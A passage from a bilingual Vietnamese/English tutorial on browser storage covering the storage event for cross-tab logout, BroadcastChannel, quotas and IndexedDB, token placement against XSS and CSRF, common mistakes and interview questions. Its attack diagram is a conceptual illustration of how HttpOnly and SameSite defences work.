      const expiresAt = ttlMs ? Date.now() + ttlMs : null
      localStorage.setItem(key, JSON.stringify({ value, expiresAt }))
    } catch {
      // quota exceeded or storage disabled: degrade gracefully
    }
  },
}
```

:::vi
## 8. Sự kiện storage: các tab nói chuyện với nhau thế nào

Vì localStorage dùng chung giữa các tab, trình duyệt cung cấp sự kiện `storage` để các tab biết khi dữ liệu đổi. Cơ chế chính xác:

1. Tab A gọi `localStorage.setItem('auth:logout', '1735372800000')`.
2. Trình duyệt cập nhật vùng localStorage của origin. Nếu giá trị **không đổi** (key đã có đúng giá trị đó), thao tác coi như không làm gì và **không có sự kiện**.
3. Nếu có thay đổi, trình duyệt xếp một task để bắn sự kiện `storage` trên `window` của **mọi document khác** cùng origin đang dùng vùng lưu trữ đó: tab B, tab C, iframe cùng origin.
4. **Tab A, nơi thực hiện thay đổi, không nhận sự kiện.** Đây là điểm hay bị hiểu sai: sự kiện dùng để thông báo cho "người khác", không phải cho chính mình.
5. Đối tượng sự kiện có `key`, `oldValue`, `newValue`, `url` (trang đã thay đổi) và `storageArea`. Khi gọi `clear()`, `key` là `null`.

Hệ quả thực tế từ bước 2: nếu muốn dùng một key làm "tín hiệu" (ví dụ đăng xuất), hãy ghi một giá trị **luôn thay đổi**, như timestamp. Ghi `'1'` hai lần liên tiếp sẽ chỉ bắn sự kiện lần đầu.

Sơ đồ dưới đây cho thấy luồng đồng bộ đăng xuất giữa ba tab.
:::
:::en
## 8. The storage event: how tabs talk to each other

Since localStorage is shared between tabs, the browser provides the `storage` event so tabs know when data changes. The exact mechanism:

1. Tab A calls `localStorage.setItem('auth:logout', '1735372800000')`.
2. The browser updates the origin's localStorage area. If the value **didn't change** (the key already had exactly that value), the operation is a no-op and **no event fires**.
3. If something changed, the browser queues a task to fire a `storage` event on the `window` of **every other document** of the same origin using that storage area: tab B, tab C, same-origin iframes.
4. **Tab A, which made the change, does not receive the event.** This is often misunderstood: the event notifies "everyone else", not yourself.
5. The event object has `key`, `oldValue`, `newValue`, `url` (the page that made the change) and `storageArea`. After `clear()`, `key` is `null`.

The practical consequence of step 2: if you use a key as a "signal" (e.g. logout), write a value that **always changes**, such as a timestamp. Writing `'1'` twice in a row only fires the event the first time.

The diagram below shows the logout sync flow across three tabs.
:::

```mermaid
sequenceDiagram
    participant A as Tab A
    participant LS as localStorage area
    participant B as Tab B
    participant C as Tab C
    A->>A: user clicks Logout
    A->>LS: setItem auth-logout = timestamp
    LS-->>B: storage event with key and newValue
    LS-->>C: storage event with key and newValue
    Note over A: Tab A gets no storage event
    B->>B: clear in-memory state, go to /login
    C->>C: clear in-memory state, go to /login
```

```js
// Tab that logs out
async function logout() {
  await fetch('/api/logout', { method: 'POST', credentials: 'include' }) // server clears the HttpOnly cookie
  localStorage.setItem('auth:logout', String(Date.now())) // always a new value, so the event fires
  window.location.assign('/login')
}

// Every tab listens
window.addEventListener('storage', (e) => {
  if (e.key === 'auth:logout') window.location.assign('/login')
})

// Alternative designed for messaging: BroadcastChannel (nothing is persisted)
const channel = new BroadcastChannel('auth')
channel.onmessage = (e) => { if (e.data === 'logout') window.location.assign('/login') }
// channel.postMessage('logout')
```

:::vi
`BroadcastChannel` là API được thiết kế riêng cho việc nhắn tin giữa các ngữ cảnh cùng origin (tab, iframe, worker). Khác với sự kiện `storage`, nó không cần ghi gì xuống storage, gửi được object (qua structured clone) chứ không chỉ chuỗi. Nhược điểm nhỏ: tin nhắn không được lưu lại, tab mở sau sẽ không nhận được tin cũ.
:::
:::en
`BroadcastChannel` is an API designed specifically for messaging between same-origin contexts (tabs, iframes, workers). Unlike the `storage` event, it doesn't write anything to storage and can send objects (via structured clone), not just strings. The small downside: messages aren't persisted, so a tab opened later won't receive earlier messages.
:::

:::vi
## 9. Quota, eviction và IndexedDB

**Quota.** Web Storage có giới hạn cố định nhỏ cho mỗi origin. IndexedDB, Cache API (của Service Worker) và các storage hiện đại khác thì dùng chung một **quota** lớn hơn nhiều, do trình duyệt tính dựa trên dung lượng đĩa. Bạn có thể hỏi trình duyệt bằng `navigator.storage.estimate()`, trả về dung lượng đã dùng và quota ước tính.

**Eviction (bị xoá tự động).** Mặc định dữ liệu của một origin ở chế độ **best-effort**: khi đĩa gần đầy, trình duyệt có quyền xoá dữ liệu của những origin ít được dùng gần đây mà không hỏi. Gọi `navigator.storage.persist()` để xin chế độ **persistent**; trình duyệt có thể đồng ý hoặc từ chối tuỳ chính sách (ví dụ dựa trên mức độ người dùng tương tác với site). Ngoài ra, các tính năng chống theo dõi có thể xoá dữ liệu: Safari từng công bố chính sách xoá dữ liệu do script ghi của những site mà người dùng không tương tác trong một khoảng thời gian. Kết luận thiết kế: **coi storage phía client là cache có thể mất bất kỳ lúc nào**, dữ liệu quan trọng phải có bản gốc ở server.

**Phân vùng (partitioning).** Khi trang của bạn bị nhúng trong iframe ở site khác, các trình duyệt hiện đại có xu hướng phân vùng storage và cookie của iframe đó theo site cha (top-level site), và nhiều trình duyệt chặn hoặc hạn chế third-party cookie. Vì vậy một widget nhúng ở hai site khác nhau có thể thấy hai localStorage khác nhau. Chi tiết khác nhau theo trình duyệt và thay đổi theo thời gian, nên cần kiểm tra trên trình duyệt mục tiêu.

**IndexedDB khác Web Storage thế nào.** IndexedDB là một cơ sở dữ liệu thật sự trong trình duyệt:
1. Dữ liệu tổ chức theo **database → object store → record**, có thể tạo **index** để truy vấn theo trường.
2. Lưu được hầu hết giá trị JS qua **structured clone**: object, mảng, `Date`, `Blob`, `File`, `Map`. Không cần `JSON.stringify`.
3. Mọi thao tác đều **bất đồng bộ** và nằm trong **transaction**, nên không chặn main thread và đảm bảo một nhóm thao tác hoặc thành công hết hoặc không có gì.
4. Dùng được trong Web Worker và Service Worker (localStorage thì không), nên là nền tảng cho ứng dụng offline.

API gốc dựa trên sự kiện và khá rườm rà, nên thực tế người ta thường dùng thư viện bọc như `idb` (bọc bằng Promise) hoặc Dexie.
:::
:::en
## 9. Quotas, eviction and IndexedDB

**Quota.** Web Storage has a small fixed limit per origin. IndexedDB, the Cache API (used by Service Workers) and other modern storage share a much larger **quota**, which the browser computes based on disk space. You can ask with `navigator.storage.estimate()`, which returns the usage and estimated quota.

**Eviction.** By default an origin's data is **best-effort**: when the disk runs low, the browser may delete data of the least recently used origins without asking. Call `navigator.storage.persist()` to request **persistent** mode; the browser may grant or deny it depending on its policy (e.g. based on how much the user engages with the site). Anti-tracking features may also delete data: Safari has announced a policy of deleting script-written data for sites the user hasn't interacted with for a period of time. The design conclusion: **treat client-side storage as a cache that can vanish at any moment**; important data needs a source of truth on the server.

**Partitioning.** When your page is embedded in an iframe on another site, modern browsers tend to partition that iframe's storage and cookies by the top-level site, and many browsers block or restrict third-party cookies. So a widget embedded on two different sites may see two different localStorages. The details differ by browser and change over time, so test on your target browsers.

**How IndexedDB differs from Web Storage.** IndexedDB is a real database in the browser:
1. Data is organized as **database → object store → record**, and you can create **indexes** to query by field.
2. It stores most JS values via **structured clone**: objects, arrays, `Date`, `Blob`, `File`, `Map`. No `JSON.stringify` needed.
3. Every operation is **asynchronous** and runs inside a **transaction**, so it doesn't block the main thread and guarantees a group of operations either all succeed or none do.
4. It's usable in Web Workers and Service Workers (localStorage isn't), which makes it the foundation for offline apps.

The raw API is event-based and verbose, so in practice people use wrappers like `idb` (Promise-based) or Dexie.
:::

```js
// How much can this origin store, and can we avoid eviction?
const { usage, quota } = await navigator.storage.estimate()
console.log(`using ${usage} of about ${quota} bytes`)
const persisted = await navigator.storage.persist() // true if the browser granted it
```

:::vi
## 10. Lưu token ở đâu? Câu hỏi kinh điển

Không có câu trả lời "luôn đúng". Đây là bài toán chọn **loại tấn công** bạn muốn phải phòng, dựa trên cơ chế đã phân tích ở trên:

**Token trong localStorage, gửi qua header `Authorization`.**
- Vì trình duyệt không tự gửi, trang độc ở site khác không thể khiến request mang token: **miễn nhiễm CSRF**.
- Nhưng **mọi script chạy trên trang đều đọc được**, kể cả thư viện bên thứ ba hay script quảng cáo. Một lỗ XSS (hoặc một package npm bị chèn mã độc) là token bị gửi đi và dùng được từ máy khác cho tới khi hết hạn.

**Token trong cookie `HttpOnly; Secure; SameSite`.**
- JS không đọc được (phần 6), nên XSS **không mang token đi được**.
- Đổi lại, vì trình duyệt tự gửi, phải phòng **CSRF**: `SameSite=Lax` hoặc `Strict` chặn phần lớn, thêm CSRF token cho các hệ thống có subdomain kém tin cậy hoặc phải dùng `SameSite=None`.
- Khi frontend và API khác origin, cần `fetch(..., { credentials: 'include' })` và server cấu hình CORS cho phép credentials (xem [CORS](#/fullstack/fresher/cors)).

**Khuyến nghị phổ biến hiện nay:**
- Session id hoặc refresh token để trong cookie `HttpOnly; Secure; SameSite` (lý tưởng là có tiền tố `__Host-`).
- Nếu dùng access token ngắn hạn, giữ nó **trong bộ nhớ** (một biến JS). Reload làm mất nó thì gọi endpoint refresh, dùng cookie refresh để lấy token mới.
- Dù chọn cách nào, **chống XSS vẫn là ưu tiên số một**: kẻ tấn công có XSS vẫn gửi được request thay người dùng ngay trên trang, kể cả khi không đọc được cookie.

Sơ đồ dưới đây so sánh hai kịch bản tấn công. Ở kịch bản XSS, cookie `HttpOnly` chặn việc lấy cắp. Ở kịch bản CSRF, `SameSite=Lax` khiến request POST cross-site không mang cookie.
:::
:::en
## 10. Where should the token go? The classic question

There's no "always right" answer. It's a choice of **which attack** you'd rather defend against, based on the mechanisms above:

**Token in localStorage, sent via an `Authorization` header.**
- Since the browser doesn't attach it automatically, a malicious page on another site can't make a request carry the token: **immune to CSRF**.
- But **every script running on the page can read it**, including third-party libraries and ad scripts. One XSS hole (or a compromised npm package) and the token is exfiltrated and usable from another machine until it expires.

**Token in an `HttpOnly; Secure; SameSite` cookie.**
- JS can't read it (section 6), so XSS **can't carry the token away**.
- In exchange, since the browser sends it automatically, you must defend against **CSRF**: `SameSite=Lax` or `Strict` stops most of it; add a CSRF token for systems with less-trusted subdomains or that must use `SameSite=None`.
- When the frontend and API are on different origins, you need `fetch(..., { credentials: 'include' })` and a server CORS configuration that allows credentials (see [CORS](#/fullstack/fresher/cors)).

**The common recommendation today:**
- Keep the session id or refresh token in an `HttpOnly; Secure; SameSite` cookie (ideally with the `__Host-` prefix).
- If you use a short-lived access token, keep it **in memory** (a JS variable). When a reload loses it, call the refresh endpoint, which uses the refresh cookie to issue a new one.
- Whatever you choose, **preventing XSS is still priority one**: an attacker with XSS can still send requests as the user from within the page, even without reading the cookie.

The diagram below compares the two attack scenarios. In the XSS scenario, the `HttpOnly` cookie prevents theft. In the CSRF scenario, `SameSite=Lax` means the cross-site POST carries no cookie.
:::

```mermaid
sequenceDiagram
    participant E as evil.com page
    participant V as Victim browser
    participant S as shop.com server
    Note over E,S: CSRF attempt
    E->>V: hidden form auto-submits POST shop.com/transfer
    V->>V: cross-site POST and sid is SameSite=Lax so drop cookie
    V->>S: POST /transfer without Cookie
    S-->>V: 401 not logged in
    Note over E,S: XSS on shop.com
    V->>V: injected script reads document.cookie
    V->>E: sends string without sid because sid is HttpOnly
    Note over V: script can still call shop.com APIs while page is open
```

:::vi
Chi tiết luồng đăng nhập và refresh token ở bài [đăng nhập end-to-end](#/fullstack/junior/auth-end-to-end), các tấn công XSS, CSRF ở bài [bảo mật frontend](#/frontend/middle/frontend-security).
:::
:::en
The login and refresh flow is detailed in [end-to-end login](#/fullstack/junior/auth-end-to-end), and XSS and CSRF attacks in [frontend security](#/frontend/middle/frontend-security).
:::

:::vi
## 11. Chọn cái nào cho việc gì?

- **Phiên đăng nhập:** cookie `HttpOnly; Secure; SameSite`, vì server cần nó ở mọi request và JS không cần đọc.
- **Tuỳ chọn giao diện** (theme, ngôn ngữ, sidebar thu gọn): localStorage. Nhưng nếu server cần biết để render đúng ngay từ HTML đầu tiên (SSR), dùng cookie thường. Nếu không, trang sẽ nháy theme sáng rồi mới chuyển sang tối sau khi JS chạy.
- **Dữ liệu chỉ cho một tab** (bước hiện tại của wizard, bộ lọc tạm): sessionStorage. Hai tab mở cùng wizard sẽ không giẫm lên nhau.
- **Bản nháp form:** localStorage, có thời hạn, ghi có debounce, và xoá khi submit thành công.
- **Dữ liệu lớn, offline, file, ảnh:** IndexedDB.
- **State dùng chung giữa các component:** **không** cần storage, dùng state trong bộ nhớ (xem [quản lý state](#/frontend/middle/state-management)). Chỉ persist những gì thật sự phải sống qua reload.

**Không bao giờ lưu** mật khẩu, số thẻ hay dữ liệu nhạy cảm dạng rõ ở bất kỳ storage nào phía client. Và nhớ rằng người dùng **đọc và sửa được** mọi thứ trong storage, kể cả cookie không `HttpOnly`, qua tab Application của DevTools. Vì vậy không được tin dữ liệu đó: không lưu `isAdmin: true` rồi dựa vào đó để phân quyền. Mọi quyết định phân quyền phải nằm ở server.
:::
:::en
## 11. Which one for what?

- **Login session:** an `HttpOnly; Secure; SameSite` cookie, because the server needs it on every request and JS doesn't need to read it.
- **UI preferences** (theme, language, collapsed sidebar): localStorage. But if the server needs it to render correctly in the very first HTML (SSR), use a regular cookie. Otherwise the page flashes the light theme before switching to dark once JS runs.
- **Per-tab data** (current wizard step, temporary filters): sessionStorage. Two tabs running the same wizard won't trample each other.
- **Form drafts:** localStorage with an expiry, debounced writes, cleared on successful submit.
- **Large data, offline, files, images:** IndexedDB.
- **State shared between components:** you **don't** need storage; use in-memory state (see [state management](#/frontend/middle/state-management)). Only persist what genuinely must survive a reload.

**Never store** passwords, card numbers or sensitive data in plain form in any client-side storage. And remember users can **read and edit** everything in storage, including non-`HttpOnly` cookies, through the DevTools Application panel. So don't trust it: don't store `isAdmin: true` and base authorization on it. Every authorization decision belongs on the server.
:::

:::vi
## 12. Lỗi hay gặp

- **Lưu object mà quên `JSON.stringify`**, đọc ra chuỗi `"[object Object]"`. Tương tự, lưu `false` rồi kiểm tra `if (getItem('ok'))` luôn đúng vì `"false"` là chuỗi khác rỗng.
- **`JSON.parse` dữ liệu hỏng không bọc `try/catch`**: một giá trị bị sửa tay hay ghi dở làm crash cả app ngay lúc khởi động.
- **Đọc localStorage khi render phía server** (Next.js SSR): `localStorage is not defined`, vì server không có `window`. Chỉ đọc trong `useEffect` hoặc sau khi kiểm tra môi trường.
- **Cookie `SameSite=None` mà không có `Secure`**: trình duyệt từ chối lưu cookie, và bạn không thấy lỗi nào trong code (chỉ có cảnh báo trong DevTools).
- **Xoá cookie với `Path` hoặc `Domain` khác lúc tạo**: cookie cũ vẫn còn, người dùng "đăng xuất không được".
- **Đặt `Domain=shop.com` vì nghĩ là chặt hơn**: thực ra nó mở cookie cho mọi subdomain.
- **Nghĩ tab gọi `setItem` cũng nhận sự kiện `storage`**, hoặc ghi cùng một giá trị rồi thắc mắc sao tab khác không phản ứng.
- **Nghĩ sessionStorage được chia sẻ giữa các tab**, rồi thắc mắc vì sao tab mới mất dữ liệu.
- **Dùng storage làm nguồn phân quyền**, hoặc lưu dữ liệu nhạy cảm.
- **Không đặt hạn và không dọn dẹp**, storage đầy dần và bắt đầu ném lỗi quota.
:::
:::en
## 12. Common mistakes

- **Storing an object without `JSON.stringify`**, then reading back `"[object Object]"`. Likewise, storing `false` and checking `if (getItem('ok'))` is always true, because `"false"` is a non-empty string.
- **`JSON.parse` on corrupted data without `try/catch`**: one hand-edited or half-written value crashes the whole app at startup.
- **Reading localStorage during server rendering** (Next.js SSR): `localStorage is not defined`, because the server has no `window`. Read it in `useEffect` or after checking the environment.
- **A `SameSite=None` cookie without `Secure`**: the browser refuses to store it, and your code sees no error (only a warning in DevTools).
- **Deleting a cookie with a different `Path` or `Domain` than it was created with**: the old cookie stays, and the user "can't log out".
- **Setting `Domain=shop.com` thinking it's stricter**: it actually opens the cookie to every subdomain.
- **Expecting the tab that called `setItem` to receive the `storage` event**, or writing the same value and wondering why other tabs don't react.
- **Assuming sessionStorage is shared between tabs**, then wondering why a new tab has no data.
- **Using storage as a source of authorization**, or storing sensitive data.
- **No expiry and no cleanup**, so storage slowly fills up and starts throwing quota errors.
:::

:::vi
## 13. Câu hỏi phỏng vấn
:::
:::en
## 13. Interview questions
:::

<details>
<summary>Q1. So sánh cookie, localStorage và sessionStorage. / Compare cookies, localStorage and sessionStorage.</summary>

:::vi
Khác biệt cốt lõi là ai dùng dữ liệu. Cookie nằm trong cookie jar của trình duyệt và được tầng network **tự gửi** kèm mọi request khớp domain, path, Secure và SameSite; nó nhỏ, khoảng 4KB, có thời hạn và các cờ bảo mật như `HttpOnly`; hợp cho session vì server cần nó. localStorage và sessionStorage chỉ JavaScript đọc ghi, không bao giờ tự lên server, dung lượng vài MB, API đồng bộ và chỉ lưu chuỗi. localStorage dùng chung cho mọi tab cùng origin và tồn tại tới khi bị xoá; sessionStorage gắn với cặp tab và origin, sống qua reload nhưng mất khi đóng tab.
:::
:::en
The core difference is who uses the data. Cookies live in the browser's cookie jar and the network layer **automatically sends** them with every request matching their domain, path, Secure and SameSite rules; they're small, about 4KB, have an expiry and security flags like `HttpOnly`; good for sessions because the server needs them. localStorage and sessionStorage are only read and written by JavaScript, never sent to the server on their own, hold a few MB, have a synchronous API and store strings only. localStorage is shared by every tab of the origin and persists until cleared; sessionStorage is tied to a tab and origin pair, survives reloads, and is gone when the tab closes.
:::

</details>

<details>
<summary>Q2. Bạn lưu access token ở đâu, vì sao? / Where would you store an access token, and why?</summary>

:::vi
Tôi ưu tiên cookie `HttpOnly; Secure; SameSite` cho session hoặc refresh token, vì JavaScript không đọc được nên một lỗ XSS cũng không mang token đi dùng ở máy khác được. Access token ngắn hạn, nếu có, tôi giữ trong bộ nhớ và lấy lại bằng refresh token khi reload. Cái giá là phải phòng CSRF, vì trình duyệt tự gửi cookie: `SameSite=Lax` chặn POST cross-site, kèm CSRF token nếu hệ thống có subdomain kém tin cậy, và không để GET thay đổi dữ liệu. localStorage thì miễn nhiễm CSRF nhưng mọi script trên trang đều đọc được. Dù chọn cách nào, chống XSS vẫn quan trọng nhất, vì XSS vẫn gửi request thay người dùng được ngay trên trang.
:::
:::en
I prefer an `HttpOnly; Secure; SameSite` cookie for the session or refresh token, because JavaScript can't read it, so even an XSS hole can't carry the token off to another machine. A short-lived access token, if any, I keep in memory and recover via the refresh token on reload. The cost is defending against CSRF, since the browser sends cookies automatically: `SameSite=Lax` blocks cross-site POSTs, plus a CSRF token if the system has less-trusted subdomains, and GET must never change data. localStorage is immune to CSRF, but any script on the page can read it. Either way, preventing XSS matters most, because XSS can still send requests as the user from within the page.
:::

</details>

<details>
<summary>Q3. SameSite Strict, Lax, None khác nhau thế nào? "Same site" được tính ra sao? / What's the difference between SameSite Strict, Lax and None? How is "same site" determined?</summary>

:::vi
Site là scheme cộng registrable domain, tức eTLD+1, nên `api.shop.com` và `shop.com` cùng site dù khác origin, còn hai subdomain của `github.io` là hai site khác nhau. Request là cross-site khi trang khởi tạo và URL đích khác site. `Strict` không bao giờ gửi cookie trong request cross-site, kể cả bấm link từ site khác vào, nên người dùng thấy như bị đăng xuất. `Lax` vẫn gửi khi điều hướng top-level bằng method an toàn như GET, nhưng không gửi với fetch, ảnh, iframe hay form POST cross-site, nên chặn được CSRF dạng POST; trình duyệt Chromium mặc định dùng `Lax` khi không khai báo. `None` luôn gửi và bắt buộc kèm `Secure`, dùng cho cookie trong iframe nhúng. Lưu ý SameSite không bảo vệ trước tấn công từ một subdomain cùng site.
:::
:::en
A site is scheme plus registrable domain, i.e. eTLD+1, so `api.shop.com` and `shop.com` are the same site despite being different origins, while two subdomains of `github.io` are different sites. A request is cross-site when the initiating page and the target URL are on different sites. `Strict` never sends the cookie on cross-site requests, not even when following a link from another site, so users look logged out. `Lax` still sends it on top-level navigations with a safe method like GET, but not on cross-site fetches, images, iframes or form POSTs, which blocks POST-based CSRF; Chromium browsers default to `Lax` when unspecified. `None` always sends it and requires `Secure`; it's for cookies in embedded iframes. Note SameSite doesn't protect against attacks from a same-site subdomain.
:::

</details>

<details>
<summary>Q4. Làm sao đồng bộ đăng xuất giữa nhiều tab? / How do you sync logout across tabs?</summary>

:::vi
Dùng sự kiện `storage`: khi một tab thay đổi localStorage, trình duyệt bắn sự kiện này trên mọi document khác cùng origin, nhưng không bắn ở chính tab đã ghi. Tab đăng xuất gọi API để server xoá cookie, rồi ghi key `auth:logout` với giá trị là timestamp. Phải dùng giá trị luôn thay đổi, vì ghi lại đúng giá trị cũ thì không có sự kiện. Các tab khác lắng nghe, xoá state trong bộ nhớ và chuyển về trang đăng nhập. Cách khác là `BroadcastChannel`, API được thiết kế riêng để nhắn tin giữa các tab cùng origin, gửi được object và không phải ghi gì xuống storage.
:::
:::en
Use the `storage` event: when one tab changes localStorage, the browser fires it on every other document of the same origin, but not on the tab that wrote. The logging-out tab calls the API so the server clears the cookie, then writes an `auth:logout` key whose value is a timestamp. It must be a value that always changes, because rewriting the same value fires no event. Other tabs listen, clear their in-memory state and redirect to login. The alternative is `BroadcastChannel`, an API designed for messaging between same-origin tabs, which can send objects and doesn't write anything to storage.
:::

</details>

<details>
<summary>Q5. Người dùng bấm "Đăng xuất" nhưng vẫn còn đăng nhập. Bạn debug thế nào? / A user clicks "Log out" but stays logged in. How do you debug it?</summary>

:::vi
Tôi mở tab Application của DevTools xem cookie, và tab Network xem response của request logout. Nguyên nhân hay gặp nhất: header `Set-Cookie` dùng để xoá có `Path` hoặc `Domain` khác với lúc tạo, nên trình duyệt coi đó là cookie khác và cookie cũ vẫn còn; trong tab Application sẽ thấy hai cookie cùng tên. Nguyên nhân thứ hai: cookie session là `HttpOnly` nhưng code lại cố xoá bằng `document.cookie`, việc này không có tác dụng, phải để server xoá. Thứ ba: frontend ở origin khác mà request logout không gửi `credentials: 'include'`, nên server không nhận và không xoá được cookie. Cuối cùng, kiểm tra state trong bộ nhớ hoặc token trong localStorage còn sót lại phía client.
:::
:::en
I open the DevTools Application panel to look at the cookies, and the Network panel to look at the logout response. The most common cause: the `Set-Cookie` header meant to delete it has a different `Path` or `Domain` from the original, so the browser treats it as a different cookie and the old one remains; the Application panel shows two cookies with the same name. Second cause: the session cookie is `HttpOnly` but the code tries to delete it via `document.cookie`, which has no effect; the server must clear it. Third: the frontend is on another origin and the logout request doesn't send `credentials: 'include'`, so the server never gets the cookie and can't clear it. Finally, check for leftover in-memory state or a token in localStorage on the client.
:::

</details>

<details>
<summary>Q6. Vì sao gặp lỗi "localStorage is not defined" trong Next.js? / Why do you get "localStorage is not defined" in Next.js?</summary>

:::vi
Vì component được render trên server trước, và môi trường Node.js không có `window` hay `localStorage`. Cách sửa là chỉ đọc localStorage trong `useEffect`, vốn chỉ chạy trên trình duyệt, hoặc kiểm tra `typeof window !== 'undefined'`. Cần cẩn thận để lần render đầu trên client khớp với HTML từ server, nếu không sẽ gặp lỗi hydration mismatch: render giá trị mặc định trước, rồi cập nhật sau khi effect đọc được storage. Với dữ liệu như theme mà server cần biết ngay để tránh nháy giao diện, nên lưu trong cookie vì cookie đi kèm request lên server.
:::
:::en
Because the component renders on the server first, and the Node.js environment has no `window` or `localStorage`. The fix is reading localStorage only in `useEffect`, which runs only in the browser, or checking `typeof window !== 'undefined'`. Make sure the first client render matches the server HTML, or you'll get a hydration mismatch: render a default first, then update once the effect has read storage. For data like the theme that the server needs immediately to avoid a flash, store it in a cookie, since cookies travel with the request to the server.
:::

</details>

:::vi
## 14. Tóm tắt

- Cookie là bản ghi trong cookie jar, được tầng network tự gửi kèm request khớp **hạn dùng, Domain, Path, Secure, SameSite**; danh tính của cookie là (tên, domain, path).
- `Domain` làm phạm vi rộng ra cho cả subdomain; không đặt `Domain` là host-only. Tiền tố `__Host-` khoá cookie vào một host.
- `HttpOnly` giấu cookie khỏi JS nên XSS không mang session đi được; `SameSite` dựa trên **site** (eTLD+1), `Lax` chặn POST cross-site nhưng giữ điều hướng GET.
- localStorage: một vùng mỗi origin, dùng chung giữa tab; sessionStorage: theo cặp tab và origin. Cả hai đồng bộ, chỉ lưu chuỗi, có thể ném lỗi.
- Sự kiện `storage` chỉ bắn ở các document **khác**, và chỉ khi giá trị thực sự đổi.
- IndexedDB cho dữ liệu lớn, bất đồng bộ, có transaction. Storage phía client có thể bị xoá: coi là cache.
- Token: cookie `HttpOnly` chống XSS đánh cắp nhưng phải phòng CSRF; localStorage ngược lại. Không bao giờ tin dữ liệu trong storage để phân quyền.
:::
:::en
## 14. Summary

- A cookie is a record in the cookie jar that the network layer automatically attaches to requests matching its **expiry, Domain, Path, Secure and SameSite**; a cookie's identity is (name, domain, path).
- `Domain` widens the scope to subdomains; omitting it makes the cookie host-only. The `__Host-` prefix locks a cookie to one host.
- `HttpOnly` hides the cookie from JS so XSS can't carry the session away; `SameSite` is based on the **site** (eTLD+1), and `Lax` blocks cross-site POSTs while allowing GET navigations.
- localStorage: one area per origin, shared by tabs; sessionStorage: per tab and origin pair. Both are synchronous, store strings only, and can throw.
- The `storage` event only fires in **other** documents, and only when the value actually changes.
- IndexedDB is for large, async, transactional data. Client storage can be evicted: treat it as a cache.
- Tokens: an `HttpOnly` cookie resists theft via XSS but needs CSRF defences; localStorage is the opposite. Never trust stored data for authorization.
:::
